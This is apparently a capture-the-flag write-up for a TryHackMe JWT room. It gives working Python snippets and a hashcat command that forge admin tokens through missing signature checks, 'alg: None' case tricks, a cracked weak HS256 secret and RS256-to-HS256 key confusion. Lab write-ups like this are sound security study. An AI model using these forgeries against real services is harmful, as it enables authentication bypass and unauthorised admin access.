# JWT Attacks — Forging Tokens (PyJWT)

**Platform:** TryHackMe (JWT Security) · **Vuln:** multiple JWT misconfigurations

Four techniques across the room, all forging an `admin` claim:

## 1. Missing signature verification (`verify_signature: False`)
Server accepts any signature. Forge payload with `admin:1` (or `admin:"1"`),
strip/empty the signature. In this room, success also needed
`username:admin` in both the token payload **and** the URL parameter.
```python
import base64, json
def b64(d): return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()
header  = {"alg":"HS256","typ":"JWT"}
payload = {"username":"admin","admin":1}
token = f"{b64(header)}.{b64(payload)}."   # empty signature
```

## 2. `alg: none` confusion
PyJWT blocklists lowercase `none`, so use capital **`None`** (or `nOnE`), no signature.
```python
header = {"alg":"None","typ":"JWT"}
token  = f"{b64(header)}.{b64(payload)}."
```

## 3. Weak symmetric secret (HS256)
Crack the secret, then sign normally.
```bash
hashcat -m 16500 token.txt /usr/share/wordlists/rockyou.txt   # secret was literally "secret"
```
```python
import jwt
token = jwt.encode({"username":"admin","admin":1}, "secret", algorithm="HS256")
```

## 4. RS256 → HS256 algorithm confusion
Server gives an RSA **public** key. Sign an HS256 token using that public key
bytes as the HMAC secret (server verifies with the same public key, thinking RS256).
Convert key formats with `ssh-keygen` / `openssl` (PEM, DER, raw SSH bytes) — this
one stayed finicky; try each representation as the HMAC key.

## Gotchas
- Base64 **URL-safe** vs standard matters; strip `=` padding.
- Terminal line-wrapping corrupts long tokens in shell vars → build/send in Python
  or write to `/tmp/exploit.py` via heredoc to avoid shell escaping.

---

<div align="center">

**Author / Gresa Hisa**

</div>
